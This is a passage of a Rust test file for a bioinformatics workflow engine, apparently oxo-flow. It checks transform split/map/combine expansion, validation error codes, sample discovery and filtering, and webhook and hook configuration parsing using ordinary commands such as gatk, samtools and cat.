        &["transform rule 'chunked'", "empty split.by"],
    );
}

#[test]
fn expand_transform_rejects_degenerate_split_n_matrix() {
    let workflow = |n: &str| {
        format!(
            r#"
        [workflow]
        name = "split_n_matrix"

        [[rules]]
        name = "chunked"
        input = ["sample.bam"]
        output = ["merged.vcf"]

        [rules.transform.split]
        by = "chunk"
        n = "{n}"

        [rules.transform]
        map = "call {{input}}"

        [rules.transform.combine]
        shell = "cat {{chunks}} > {{output}}"
        "#
        )
    };
    // zero / negative / non-integer / above the shared expansion cap /
    // integer overflow — each must name the rule, the raw value and the
    // reason, never plan a single chunk fallback.
    for (n, needle) in [
        ("0", "must be greater than zero"),
        ("-3", "is negative"),
        ("not-a-number", "neither a positive integer"),
        ("100001", "expansion cap"),
        ("99999999999999999999999999", "neither a positive integer"),
    ] {
        let message = expand_err_containing(&workflow(n), &["transform rule 'chunked'", n]);
        assert!(message.contains(needle), "n={n}: {message}");
    }
}

#[test]
fn expand_transform_rejects_no_split_source() {
    expand_err_containing(
        r#"
        [workflow]
        name = "no_split_source"

        [[rules]]
        name = "chunked"
        input = ["sample.bam"]
        output = ["merged.vcf"]

        [rules.transform.split]
        by = "chunk"

        [rules.transform]
        map = "call {input}"
        "#,
        &["transform rule 'chunked'", "has no split values"],
    );
}

#[test]
fn classify_split_n_distinguishes_config_refs_from_degenerate_literals() {
    use crate::config::SplitNResolution;
    let config = WorkflowConfig::parse(
        r#"
        [workflow]
        name = "classify"

        [config]
        chunks = ["4"]
        empty = []

        [[rules]]
        name = "r"
        shell = "true"
        "#,
    )
    .unwrap();
    assert_eq!(config.classify_split_n("4"), SplitNResolution::Count(4));
    assert_eq!(
        config.classify_split_n("config.chunks"),
        SplitNResolution::Count(4)
    );
    assert_eq!(
        config.classify_split_n("config.undefined"),
        SplitNResolution::UnresolvedConfig,
        "a config ref may be supplied by --arg or a parent include"
    );
    for degenerate in ["0", "-1", "abc"] {
        assert!(matches!(
            config.classify_split_n(degenerate),
            SplitNResolution::Invalid { .. }
        ));
    }
    assert!(matches!(
        config.classify_split_n("config.empty"),
        SplitNResolution::Invalid { .. }
    ));
    assert!(matches!(
        config.classify_split_n("100001"),
        SplitNResolution::Invalid { .. }
    ));
}

#[test]
fn validate_reports_e023_for_statically_degenerate_domains() {
    // Validate is the first gate and must not wave these through; E023 is
    // the documented code (glossary + validate.md + workflow-format.md).
    let cases = [
        (
            r#"
            [workflow]
            name = "v"

            [[rules]]
            name = "per_chunk"
            input = ["in.txt"]
            output = ["chunks/{chunk}.bam"]
            shell = "cp {input} {output}"

            [rules.scatter]
            variable = "chunk"
            values = []
            "#,
            "per_chunk",
        ),
        (
            r#"
            [workflow]
            name = "v"

            [[rules]]
            name = "chunked"
            input = ["in.bam"]
            output = ["out.vcf"]

            [rules.transform.split]
            by = "chunk"
            n = "0"

            [rules.transform]
            map = "call {input}"
            "#,
            "chunked",
        ),
    ];
    for (toml, needle) in cases {
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = crate::format::validate_format(&config);
        let hits: Vec<&crate::format::Diagnostic> = result
            .errors()
            .into_iter()
            .filter(|d| d.code == "E023")
            .collect();
        assert!(!hits.is_empty(), "expected E023 for {needle}: {result:?}");
        assert!(
            hits.iter().any(|d| d.message.contains(needle)),
            "E023 must name {needle}: {hits:?}"
        );
    }

    // An empty sample group is deliberately a WARNING, not E023: the cohort
    // may be supplied at run time with `--samples @sheet.tsv`, and validate
    // takes no samples (review of #1153, D1). Expansion still fails closed
    // without a domain.
    let config = WorkflowConfig::parse(
        r#"
        [workflow]
        name = "v"

        [[sample_groups]]
        name = "cohort"
        samples = []

        [[rules]]
        name = "per_sample"
        input = ["{sample}.txt"]
        output = ["out/{sample}.txt"]
        shell = "cp {input} {output}"
        "#,
    )
    .unwrap();
    let result = crate::format::validate_format(&config);
    assert!(
        result.errors().iter().all(|d| d.code != "E023"),
        "empty sample group must not be a static error: {result:?}"
    );
    let warn = result
        .diagnostics
        .iter()
        .find(|d| d.code == "W042")
        .expect("W042 warning for the empty sample group");
    assert!(warn.message.contains("cohort"), "{warn:?}");
}

#[test]
fn validate_e023_respects_split_source_priority() {
    // Documented priority is values > values_from > n > glob. When a
    // higher-priority source is declared, a lower one is dead config: the
    // expansion never reads it, so validate must not flag it either (the
    // two gates may not disagree).
    let mut config = WorkflowConfig::parse(
        r#"
        [workflow]
        name = "priority"

        [[rules]]
        name = "chunked"
        input = ["in.bam"]
        output = ["out.vcf"]

        [rules.transform.split]
        by = "chunk"
        values = ["a", "b"]
        n = "0"

        [rules.transform]
        map = "call {chunk} {input}"
        "#,
    )
    .unwrap();
    let result = crate::format::validate_format(&config);
    assert!(
        result.errors().iter().all(|d| d.code != "E023"),
        "values wins over n, so the dead n = 0 is not statically degenerate: {result:?}"
    );
    config.apply_defaults();
    config
        .expand_wildcards()
        .expect("values source plans the map rules");
    assert_eq!(config.rules.len(), 2, "two split values, no combine stage");
}

#[test]
fn expand_transform_split_map_combine() {
    let toml = r#"
        [workflow]
        name = "test"
        version = "1.0.0"

        [config]
        chromosomes = ["chr1", "chr2"]

        [[rules]]
        name = "variant_calling"
        input = ["sample.bam"]
        output = ["sample.vcf.gz"]
        threads = 8

        [rules.transform.split]
        by = "chr"
        values_from = "config.chromosomes"

        [rules.transform]
        map = "gatk HaplotypeCaller -I {input} -L {chr} -O .oxo-flow/chunks/{chr}.g.vcf.gz"

        [rules.transform.combine]
        shell = "gatk GatherVcfs {chunks} -O {output}"
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();

    // Should have 2 map rules + 1 combine rule = 3 rules
    assert_eq!(config.rules.len(), 3);

    // Check map rules
    let map1 = &config.rules[0];
    assert!(map1.name.contains("chr1"));
    assert!(map1.shell.as_ref().unwrap().contains("chr1"));

    let map2 = &config.rules[1];
    assert!(map2.name.contains("chr2"));
    assert!(map2.shell.as_ref().unwrap().contains("chr2"));

    // Check combine rule
    let combine = &config.rules[2];
    assert!(combine.name.contains("combine"));
    assert!(combine.shell.as_ref().unwrap().contains("GatherVcfs"));
}

/// Issue #1477: a `[[values]]` table referenced ONLY from `transform.map` /
/// `transform.combine.shell` must drive the values fan-out and bake both
/// placeholder spellings into the generated map/combine stages — exactly
/// like a reference in `shell`/`input`/`output`.
#[test]
fn expand_transform_binds_values_table_referenced_only_in_stage_texts() {
    for spelling in ["{lane}", "{values.lane}"] {
        let toml = format!(
            r#"
            [workflow]
            name = "transform-values"

            [[values]]
            name = "lane"
            values = ["L1"]

            [[rules]]
            name = "merge"
            input = ["raw/in.txt"]
            output = ["merged.txt"]
            transform = {{ split = {{ by = "part", values = ["a"] }}, map = "echo {spelling} > {{output}}", combine = {{ shell = "cat {{chunks}} > {{output}} && echo {spelling} >> {{output}}" }} }}
            "#
        );
        let mut config = WorkflowConfig::parse(&toml).unwrap();
        config.expand_wildcards().unwrap();

        let names: Vec<&str> = config.rules.iter().map(|rule| rule.name.as_str()).collect();
        assert!(
            names.contains(&"merge_lane_L1_a") && names.contains(&"merge_lane_L1_combine"),
            "transform-only values reference ({spelling}) must fan out and generate \
             map + combine instances: {names:?}"
        );
        let map = config
            .get_rule("merge_lane_L1_a")
            .expect("map instance for the values combo");
        assert_eq!(
            map.shell.as_deref(),
            Some("echo L1 > {output}"),
            "the map stage must render the values binding ({spelling}) and leave the \
             engine `{{output}}` placeholder for the executor"
        );
        let combine = config
            .get_rule("merge_lane_L1_combine")
            .expect("combine instance for the values combo");
        let combine_shell = combine.shell.as_deref().unwrap_or_default();
        assert_eq!(
            combine_shell, "cat .oxo-flow/chunks/part/a.txt > merged.txt && echo L1 >> merged.txt",
            "the combine stage must render the values binding ({spelling}) and keep \
             its own {{chunks}} injection"
        );
        assert!(!combine_shell.contains("{lane}") && !combine_shell.contains("{values.lane}"));
    }
}

/// Issue #1477 review (CRITICAL): the transform's own split variable must
/// not be mistaken for a `[[values]]` table reference. A table named like
/// `split.by` stays inactive when only the transform's bare `{split_var}`
/// names it, so each chunk keeps its own split value; the explicit
/// `{values.<split_var>}` spelling activates the table, and the bare token
/// still expands per chunk inside every outer instance.
#[test]
fn transform_split_variable_is_not_a_values_table_trigger() {
    let toml = r#"
        [workflow]
        name = "split-collision"

        [[values]]
        name = "chr"
        values = ["A", "B"]

        [[rules]]
        name = "merge"
        input = ["raw/in.txt"]
        output = ["merged.txt"]
        transform = { split = { by = "chr", values = ["1", "2"] }, map = "echo {chr} > {output}", combine = { shell = "cat {chunks} > {output}" } }
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    config.expand_wildcards().unwrap();
    let names: Vec<&str> = config.rules.iter().map(|rule| rule.name.as_str()).collect();
    assert_eq!(
        names,
        vec!["merge_1", "merge_2", "merge_combine"],
        "a same-named values table must not be activated by the transform's own split \
         placeholder: {names:?}"
    );
    assert_eq!(
        config.get_rule("merge_1").unwrap().shell.as_deref(),
        Some("echo 1 > {output}")
    );
    assert_eq!(
        config.get_rule("merge_2").unwrap().shell.as_deref(),
        Some("echo 2 > {output}")
    );
    assert_eq!(
        config.get_rule("merge_combine").unwrap().shell.as_deref(),
        Some("cat .oxo-flow/chunks/chr/1.txt .oxo-flow/chunks/chr/2.txt > merged.txt"),
        "the combine must read both distinct chunks"
    );

    // The explicit namespace still binds the table, while the bare split
    // token keeps its per-chunk value.
    let toml = r#"
        [workflow]
        name = "split-collision-explicit"

        [[values]]
        name = "chr"
        values = ["A"]

        [[rules]]
        name = "merge"
        input = ["raw/in.txt"]
        output = ["merged.txt"]
        transform = { split = { by = "chr", values = ["1", "2"] }, map = "echo {values.chr}-{chr} > {output}" }
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    config.expand_wildcards().unwrap();
    let names: Vec<&str> = config.rules.iter().map(|rule| rule.name.as_str()).collect();
    assert_eq!(
        names,
        vec!["merge_chr_A_1", "merge_chr_A_2"],
        "the explicit {{values.chr}} spelling must activate the table: {names:?}"
    );
    assert_eq!(
        config.get_rule("merge_chr_A_1").unwrap().shell.as_deref(),
        Some("echo A-1 > {output}"),
        "the namespaced form binds the table and the bare form stays the split value"
    );
    assert_eq!(
        config.get_rule("merge_chr_A_2").unwrap().shell.as_deref(),
        Some("echo A-2 > {output}")
    );
}

/// Issue #1477 review: a values table named like the split variable is
/// still bindable through the combine shell's explicit spelling, while the
/// combine stage's bare `{chunks}` keeps its injection.
#[test]
fn transform_combine_explicit_split_named_table_keeps_chunks() {
    let toml = r#"
        [workflow]
        name = "split-collision-combine"

        [[values]]
        name = "chr"
        values = ["A"]

        [[rules]]
        name = "merge"
        input = ["raw/in.txt"]
        output = ["merged.txt"]
        transform = { split = { by = "chr", values = ["1", "2"] }, map = "echo {chr} > {output}", combine = { shell = "cat {chunks} > {output} && echo {values.chr} >> {output}" } }
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    config.expand_wildcards().unwrap();
    let names: Vec<&str> = config.rules.iter().map(|rule| rule.name.as_str()).collect();
    assert_eq!(
        names,
        vec!["merge_chr_A_1", "merge_chr_A_2", "merge_chr_A_combine"],
        "{names:?}"
    );
    assert_eq!(
        config.get_rule("merge_chr_A_1").unwrap().shell.as_deref(),
        Some("echo 1 > {output}"),
        "the bare split token keeps its per-chunk value"
    );
    assert_eq!(
        config
            .get_rule("merge_chr_A_combine")
            .unwrap()
            .shell
            .as_deref(),
        Some(
            "cat .oxo-flow/chunks/chr/1.txt .oxo-flow/chunks/chr/2.txt > merged.txt && \
             echo A >> merged.txt"
        ),
        "the explicit spellings bind the table while {{chunks}} stays injected"
    );
}

/// Issue #1477 (negative): a bare `{name}` with NO declared `[[values]]`
/// table is indistinguishable from a legitimate shell brace (`awk
/// '{print $1}'`) and stays literal — no broad shell-brace scanner, no
/// fan-out. A transform stage with no values reference stays exactly as
/// authored.
#[test]
fn expand_transform_undeclared_bare_braces_stay_literal() {
    let toml = r#"
        [workflow]
        name = "transform-literal-braces"

        [[rules]]
        name = "merge"
        input = ["raw/in.txt"]
        output = ["merged.txt"]
        transform = { split = { by = "part", values = ["a"] }, map = "awk '{print $1}' {input} > {output}" }
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    config.expand_wildcards().unwrap();

    assert_eq!(config.rules.len(), 1, "no values table means no fan-out");
    let map = config.get_rule("merge_a").expect("one map instance");
    assert_eq!(
        map.shell.as_deref(),
        Some("awk '{print $1}' {input} > {output}"),
        "the awk brace program must survive untouched; only engine placeholders remain"
    );
}

/// Issue #1477: the combine stage's own `{chunks}` is engine injection, not
/// a values reference. A `[[values]]` table literally named `chunks` must
/// not hijack it (the explicit `{values.chunks}` spelling remains the way
/// to bind that table from a combine shell).
#[test]
fn transform_combine_chunks_is_not_a_values_reference() {
    let toml = r#"
        [workflow]
        name = "transform-chunks-table"

        [[values]]
        name = "chunks"
        values = ["4"]

        [[rules]]
        name = "merge"
        input = ["raw/in.txt"]
        output = ["merged.txt"]
        transform = { split = { by = "part", values = ["a"] }, map = "echo hi > {output}", combine = { shell = "cat {chunks} > {output}" } }
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    config.expand_wildcards().unwrap();

    let names: Vec<&str> = config.rules.iter().map(|rule| rule.name.as_str()).collect();
    assert_eq!(names, vec!["merge_a", "merge_combine"], "{names:?}");
    let combine = config.get_rule("merge_combine").expect("combine instance");
    assert_eq!(
        combine.shell.as_deref(),
        Some("cat .oxo-flow/chunks/part/a.txt > merged.txt"),
        "{{chunks}} must stay the combine stage's injected chunk list"
    );

    // The explicit namespaced spelling still binds the table, while the
    // stage's own `{chunks}` keeps its injection.
    let toml = r#"
        [workflow]
        name = "transform-chunks-namespace"

        [[values]]
        name = "chunks"
        values = ["4"]

        [[rules]]
        name = "merge"
        input = ["raw/in.txt"]
        output = ["merged.txt"]
        transform = { split = { by = "part", values = ["a"] }, map = "echo hi > {output}", combine = { shell = "cat {chunks} > {output} && echo {values.chunks} >> {output}" } }
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    config.expand_wildcards().unwrap();
    let names: Vec<&str> = config.rules.iter().map(|rule| rule.name.as_str()).collect();
    assert_eq!(
        names,
        vec!["merge_chunks_4_a", "merge_chunks_4_combine"],
        "{names:?}"
    );
    let combine = config
        .get_rule("merge_chunks_4_combine")
        .expect("combine instance");
    assert_eq!(
        combine.shell.as_deref(),
        Some("cat .oxo-flow/chunks/part/a.txt > merged.txt && echo 4 >> merged.txt"),
        "{{values.chunks}} binds the table; the bare {{chunks}} stays the injection"
    );
}

#[test]
fn expand_transform_preserves_execution_semantics() {
    let toml = r#"
        [workflow]
        name = "transform_semantics"

        [[rules]]
        name = "variant_calling"
        input = ["sample.bam"]
        output = ["sample.vcf.gz"]
        tags = ["variant", "production"]
        retries = 3
        localrule = true
        staging_mode = "stream"
        benchmark = "bench/{chr}.tsv"

        [rules.environment]
        docker = "biocontainers/gatk:4.5"

        [rules.transform.split]
        by = "chr"
        values = ["chr1", "chr2"]

        [rules.transform]
        map = "gatk HaplotypeCaller -I {input} -L {chr} -O {output}"

        [rules.transform.combine]
        shell = "gatk GatherVcfs {chunks} -O {output}"
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();

    assert_eq!(config.rules.len(), 3);
    for rule in &config.rules {
        assert_eq!(rule.tags, vec!["variant", "production"]);
        assert_eq!(rule.retries, 3);
        assert!(rule.localrule);
        assert_eq!(
            rule.environment.docker.as_deref(),
            Some("biocontainers/gatk:4.5")
        );
        assert_eq!(
            rule.staging_mode,
            Some(crate::storage::StagingMode::StreamFifo)
        );
        assert_eq!(rule.benchmark.as_deref(), Some("bench/{chr}.tsv"));
    }
}

#[test]
fn expand_transform_split_map_no_combine() {
    let toml = r#"
        [workflow]
        name = "test"
        version = "1.0.0"

        [config]
        chromosomes = ["chr1", "chr2", "chr3"]

        [[rules]]
        name = "parallel_qc"
        input = ["sample.bam"]

        [rules.transform.split]
        by = "chr"
        values_from = "config.chromosomes"

        [rules.transform]
        map = "samtools flagstat {input} > qc/{chr}.flagstat.txt"
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();

    // Should have 3 map rules (no combine)
    assert_eq!(config.rules.len(), 3);

    // Each rule should have its own output based on chr
    for (i, rule) in config.rules.iter().enumerate() {
        let expected_chr = ["chr1", "chr2", "chr3"][i];
        assert!(rule.name.contains(expected_chr));
    }
}

#[test]
fn expand_transform_keeps_full_extension_in_chunk_outputs() {
    let toml = r#"
        [workflow]
        name = "test"
        version = "1.0.0"

        [config]
        chromosomes = ["chr1", "chr2"]

        [[rules]]
        name = "variant_calling"
        input = ["aligned/sample.bam"]
        output = ["variants/sample.g.vcf.gz"]

        [rules.transform.split]
        by = "chr"
        values_from = "config.chromosomes"

        [rules.transform]
        map = "gatk HaplotypeCaller -R {config.reference} -I {input} -L {chr} -O {output}"
        cleanup = true

        [rules.transform.combine]
        shell = "gatk GatherVcfs {chunks} -O {output}"
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();

    // 2 map rules + 1 combine rule
    assert_eq!(config.rules.len(), 3);

    // Chunk outputs must keep the full extension so tools like GATK
    // can infer the file format (.g.vcf.gz, not a bare .gz)
    let map1 = &config.rules[0];
    assert_eq!(
        map1.output.to_vec(),
        vec![".oxo-flow/chunks/chr/chr1.g.vcf.gz".to_string()]
    );
    let map2 = &config.rules[1];
    assert_eq!(
        map2.output.to_vec(),
        vec![".oxo-flow/chunks/chr/chr2.g.vcf.gz".to_string()]
    );

    // The combine rule keeps the declared output and consumes the chunks
    let combine = &config.rules[2];
    assert_eq!(
        combine.output.to_vec(),
        vec!["variants/sample.g.vcf.gz".to_string()]
    );

    // cleanup = true propagates to the combine rule; map rules never clean up
    assert!(combine.cleanup_chunks);
    assert!(!map1.cleanup_chunks);
    assert!(!map2.cleanup_chunks);
}

#[test]
fn expand_transform_cleanup_defaults_to_false() {
    let toml = r#"
        [workflow]
        name = "test"
        version = "1.0.0"

        [config]
        chromosomes = ["chr1"]

        [[rules]]
        name = "variant_calling"
        input = ["sample.bam"]
        output = ["sample.vcf.gz"]

        [rules.transform.split]
        by = "chr"
        values_from = "config.chromosomes"

        [rules.transform]
        map = "gatk HaplotypeCaller -L {chr} -O {output}"

        [rules.transform.combine]
        shell = "gatk GatherVcfs {chunks} -O {output}"
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();

    let combine = &config.rules[1];
    assert!(!combine.cleanup_chunks);
}

#[test]
fn sample_pattern_expands_config_vars() {
    let dir = tempfile::tempdir().unwrap();
    let raw = dir.path().join("raw");
    std::fs::create_dir_all(&raw).unwrap();
    std::fs::write(raw.join("S1_R1.fastq.gz"), b"x").unwrap();

    let wf_path = dir.path().join("sp.oxoflow");
    std::fs::write(
        &wf_path,
        r#"
        [workflow]
        name = "sp"
        version = "1.0.0"
        sample_pattern = "{config.samples_dir}/{sample}_R1.fastq.gz"

        [config]
        samples_dir = "raw"
        "#,
    )
    .unwrap();
    let config = WorkflowConfig::from_file(&wf_path).unwrap();
    let group = config
        .sample_groups
        .iter()
        .find(|g| g.name == "auto-discovered")
        .expect("auto-discovered group");
    assert_eq!(group.samples, vec!["S1".to_string()]);
}

// Issue #751: a bundle run extracts the workflow into a temp dir, so the
// sample_pattern scan anchors inside the extraction and misses data the user
// keeps under --workdir. With a discovery fallback, the empty scan is retried
// against the fallback root and the samples are found there.
#[test]
fn sample_pattern_discovery_falls_back_to_workdir() {
    let dir = tempfile::tempdir().unwrap();
    let wf_dir = dir.path().join("bundle-extract");
    let raw = wf_dir.join("raw_data");
    std::fs::create_dir_all(&raw).unwrap();
    let wf_path = wf_dir.join("wf.oxoflow");
    std::fs::write(
        &wf_path,
        r#"
        [workflow]
        name = "wf"
        version = "1.0.0"
        sample_pattern = "raw_data/{sample}_R1.fastq.gz"
        "#,
    )
    .unwrap();

    // No fallback, no data: discovery misses (the pre-fix bundle symptom).
    let config = WorkflowConfig::from_file_with_discovery_fallback(&wf_path, None).unwrap();
    assert!(
        config
            .sample_groups
            .iter()
            .all(|g| g.name != "auto-discovered")
    );

    // Data lives under the workdir, not the extraction — the fallback finds it.
    let workdir = dir.path().join("workdir");
    let wd_raw = workdir.join("raw_data");
    std::fs::create_dir_all(&wd_raw).unwrap();
    std::fs::write(wd_raw.join("S1_R1.fastq.gz"), b"x").unwrap();
    std::fs::write(wd_raw.join("S2_R1.fastq.gz"), b"x").unwrap();

    let config =
        WorkflowConfig::from_file_with_discovery_fallback(&wf_path, Some(&workdir)).unwrap();
    let group = config
        .sample_groups
        .iter()
        .find(|g| g.name == "auto-discovered")
        .expect("fallback discovery should find samples");
    assert_eq!(group.samples, vec!["S1".to_string(), "S2".to_string()]);
}

// Issue #751 companion: the fallback must not double-discover when the data
// already sits inside the extraction (the primary scan wins; no duplicate
// group is pushed).
#[test]
fn sample_pattern_discovery_fallback_is_noop_when_primary_hits() {
    let dir = tempfile::tempdir().unwrap();
    let raw = dir.path().join("raw_data");
    std::fs::create_dir_all(&raw).unwrap();
    std::fs::write(raw.join("S1_R1.fastq.gz"), b"x").unwrap();

    let wf_path = dir.path().join("wf.oxoflow");
    std::fs::write(
        &wf_path,
        r#"
        [workflow]
        name = "wf"
        version = "1.0.0"
        sample_pattern = "raw_data/{sample}_R1.fastq.gz"
        "#,
    )
    .unwrap();

    let workdir = dir.path().join("workdir");
    std::fs::create_dir_all(&workdir).unwrap();
    let config =
        WorkflowConfig::from_file_with_discovery_fallback(&wf_path, Some(&workdir)).unwrap();
    let groups: Vec<_> = config
        .sample_groups
        .iter()
        .filter(|g| g.name == "auto-discovered")
        .collect();
    assert_eq!(groups.len(), 1);
    assert_eq!(groups[0].samples, vec!["S1".to_string()]);
}

#[test]
fn filter_samples_first_n_and_explicit() {
    let toml = r#"
        [workflow]
        name = "test"
        version = "1.0.0"

        [[sample_groups]]
        name = "cohort"
        samples = ["S1", "S2", "S3", "S4"]

        [[pairs]]
        pair_id = "P1"
        experiment = "S1"
        control = "S2"

        [[pairs]]
        pair_id = "P2"
        experiment = "S3"
        control = "S4"
    "#;

    // first:N takes the first N samples in workflow order and prunes
    // pairs whose samples were filtered out.
    let mut config = WorkflowConfig::parse(toml).unwrap();
    let (kept, unknown) = config.filter_samples(&["first:2".to_string()]).unwrap();
    assert_eq!(kept, vec!["S1", "S2"]);
    assert!(unknown.is_empty());
    assert_eq!(config.pairs.len(), 1);
    assert_eq!(config.pairs[0].pair_id, "P1");
    assert_eq!(
        config.config.get("samples_list").and_then(|v| v.as_str()),
        Some("S1,S2")
    );
    assert_eq!(
        config.config.get("samples_cohort").and_then(|v| v.as_str()),
        Some("S1,S2")
    );

    // Explicit names combine with first:N and preserve workflow order.
    let mut config = WorkflowConfig::parse(toml).unwrap();
    let (kept, unknown) = config
        .filter_samples(&["first:2".to_string(), "S4".to_string()])
        .unwrap();
    assert_eq!(kept, vec!["S1", "S2", "S4"]);
    assert!(unknown.is_empty());

    // Unknown names are reported, known ones still applied.
    let mut config = WorkflowConfig::parse(toml).unwrap();
    let (kept, unknown) = config.filter_samples(&["S2,S9".to_string()]).unwrap();
    assert_eq!(kept, vec!["S2"]);
    assert_eq!(unknown, vec!["S9"]);
}

#[test]
fn filter_samples_knows_pair_names() {
    // Pair experiment/control names are valid sample identifiers — an
    // explicit selection must not be reported as unknown (issue #63:
    // `--samples ready` feeds pair names into this path).
    let toml = r#"
        [workflow]
        name = "test"
        version = "1.0.0"

        [[pairs]]
        pair_id = "P1"
        experiment = "T1"
        control = "N1"

        [[rules]]
        name = "align"
        input = ["data/{experiment}.fq", "data/{control}.fq"]
        output = ["results/{experiment}_{control}.bam"]
        shell = "touch {output}"
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    let (kept, unknown) = config
        .filter_samples(&["T1".to_string(), "N1".to_string()])
        .unwrap();
    // Pair members are selectable samples in their own right (a pairs-only
    // workflow declares no group samples, so `first:N`/explicit names must
    // still address them).
    assert_eq!(kept, vec!["T1", "N1"]);
    assert!(unknown.is_empty(), "pair names are known: {unknown:?}");
    // Both sides selected → the pair survives filtering.
    assert_eq!(config.pairs.len(), 1);

    // A truly unknown name is still reported.
    let mut config = WorkflowConfig::parse(toml).unwrap();
    let (_, unknown) = config.filter_samples(&["BOGUS".to_string()]).unwrap();
    assert_eq!(unknown, vec!["BOGUS".to_string()]);
}

#[test]
fn filter_samples_invalid_spec() {
    let toml = r#"
        [workflow]
        name = "test"
        version = "1.0.0"

        [[sample_groups]]
        name = "cohort"
        samples = ["S1"]

        [[rules]]
        name = "step1"
        shell = "echo hi"
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    assert!(config.filter_samples(&["first:abc".to_string()]).is_err());
}

#[test]
fn pairs_as_regions_survive_sample_filter_drop_for_expansion() {
    // Issue #639 Behavior 1 (genome-tracks repro): a `[[pairs]]` entry can
    // be a genomic region, not a sample pair — pair_id and experiment are
    // the same non-sample name. `--samples first:1` allows only real
    // samples, the retain drops the pair, and the {pair_id}-referencing
    // rule loses its only wildcard source. Expansion must still succeed
    // (the rule falls through the no-expansion branch unexpanded — the
    // aggregated plan-time warn names it), never error on the orphan.
    let toml = r#"
        [workflow]
        name = "test"
        version = "1.0.0"

        [[sample_groups]]
        name = "cohort"
        samples = ["S1", "S2"]

        [[pairs]]
        pair_id = "chr1-1000-2000"
        experiment = "chr1-1000-2000"

        [[rules]]
        name = "plot_tracks"
        input = ["bigWigs/{pair_id}.bw"]
        output = ["tracks/{pair_id}.png"]
        shell = "touch {output}"
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    // first:1 allows only S1 → the region pair is dropped entirely.
    config.filter_samples(&["first:1".to_string()]).unwrap();
    assert!(config.pairs.is_empty(), "region pair dropped by the filter");
    config.apply_defaults();
    config.expand_wildcards().unwrap();
    // The rule stays as the unexpanded template (no expansion source) —
    // the plan-time warn carries the diagnosis the runtime gate cannot.
    assert_eq!(
        config
            .rules
            .iter()
            .map(|r| r.name.as_str())
            .collect::<Vec<_>>(),
        vec!["plot_tracks"]
    );
}

#[test]
fn workflow_meta_hooks_parse() {
    // Workflow-level terminal hooks (issue #227 item 1): on_complete
    // fires after a fully successful run, on_error after any failure.
    let toml = r#"
        [workflow]
        name = "test"
        version = "1.0.0"
        on_complete = "touch done.marker"
        on_error = "touch error.marker"

        [[rules]]
        name = "step1"
        shell = "echo hi"
    "#;
    let config = WorkflowConfig::parse(toml).unwrap();
    assert_eq!(
        config.workflow.on_complete.as_deref(),
        Some("touch done.marker")
    );
    assert_eq!(
        config.workflow.on_error.as_deref(),
        Some("touch error.marker")
    );
}

#[test]
fn webhook_section_parses_and_defaults() {
    // Issue #227 item 1: the `[webhook]` section reaches WorkflowConfig —
    // the previously dead surface. Partial sections take the serde
    // defaults (POST, [workflow_completed], 30s timeout, 3 retries).
    let toml = r#"
        [workflow]
        name = "test"
        version = "1.0.0"

        [webhook]
        url = "https://hooks.example.com/oxo"

        [[rules]]
        name = "step1"
        shell = "echo hi"
    "#;
    let config = WorkflowConfig::parse(toml).unwrap();
    let webhook = config.webhook.as_ref().expect("[webhook] parses");
    assert_eq!(webhook.url, "https://hooks.example.com/oxo");
    assert_eq!(
        webhook.events,
        vec![crate::webhook::WebhookEvent::WorkflowCompleted]
    );
    assert_eq!(webhook.max_retries, 3);
    assert_eq!(webhook.timeout_secs, 30);

    // Event selection parses.
    let full = toml.replace(
        "url = \"https://hooks.example.com/oxo\"",
        "url = \"https://hooks.example.com/oxo\"\n        events = [\"workflow_started\", \"workflow_completed\", \"workflow_failed\"]\n        secret = \"hunter2\"",
    );
    let config = WorkflowConfig::parse(&full).unwrap();
    let webhook = config.webhook.as_ref().unwrap();
    assert_eq!(webhook.events.len(), 3);
    assert_eq!(webhook.secret.as_deref(), Some("hunter2"));

    // A workflow without [webhook] stays None.
    let plain = WorkflowConfig::parse(
        "[workflow]\nname = \"t\"\n\n[[rules]]\nname = \"s\"\nshell = \"echo hi\"\n",
    )
    .unwrap();
    assert!(plain.webhook.is_none());
}

#[test]
fn override_samples_replaces_inline_samples() {
    // `--samples` explicit names replace inline [[sample_groups]] fixture
    // names instead of filtering them — the fix for "inline samples can't
    // be replaced from the CLI".
    let toml = r#"
        [workflow]
        name = "test"
        version = "1.0.0"

        [[sample_groups]]
        name = "cohort"
        samples = ["S1", "S2"]

        [[rules]]
        name = "align"
        input = ["raw/{sample}.fq"]
        output = ["aln/{sample}.bam"]
        shell = "touch {output}"
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    let kept = config
        .override_samples(&["SRR6357072".to_string(), "SRR6357076".to_string()])
        .unwrap();

    // The explicit list becomes the final set (order preserved).
    assert_eq!(kept, vec!["SRR6357072", "SRR6357076"]);
    // One group remains, reusing the original group name.
    assert_eq!(config.sample_groups.len(), 1);
    assert_eq!(config.sample_groups[0].name, "cohort");
    assert_eq!(
        config.sample_groups[0].samples,
        vec!["SRR6357072".to_string(), "SRR6357076".to_string()]
    );
    // Injected config lists track the new set.
    assert_eq!(
        config.config.get("samples_list").and_then(|v| v.as_str()),
        Some("SRR6357072,SRR6357076")
    );
    assert_eq!(
        config.config.get("samples_cohort").and_then(|v| v.as_str()),
        Some("SRR6357072,SRR6357076")
    );

    // {sample} expansion now binds to the override, not S1/S2.
    config.apply_defaults();
    config.expand_wildcards().unwrap();
    let rule_names: Vec<&str> = config.rules.iter().map(|r| r.name.as_str()).collect();
    assert!(rule_names.iter().any(|n| n.contains("SRR6357072")));
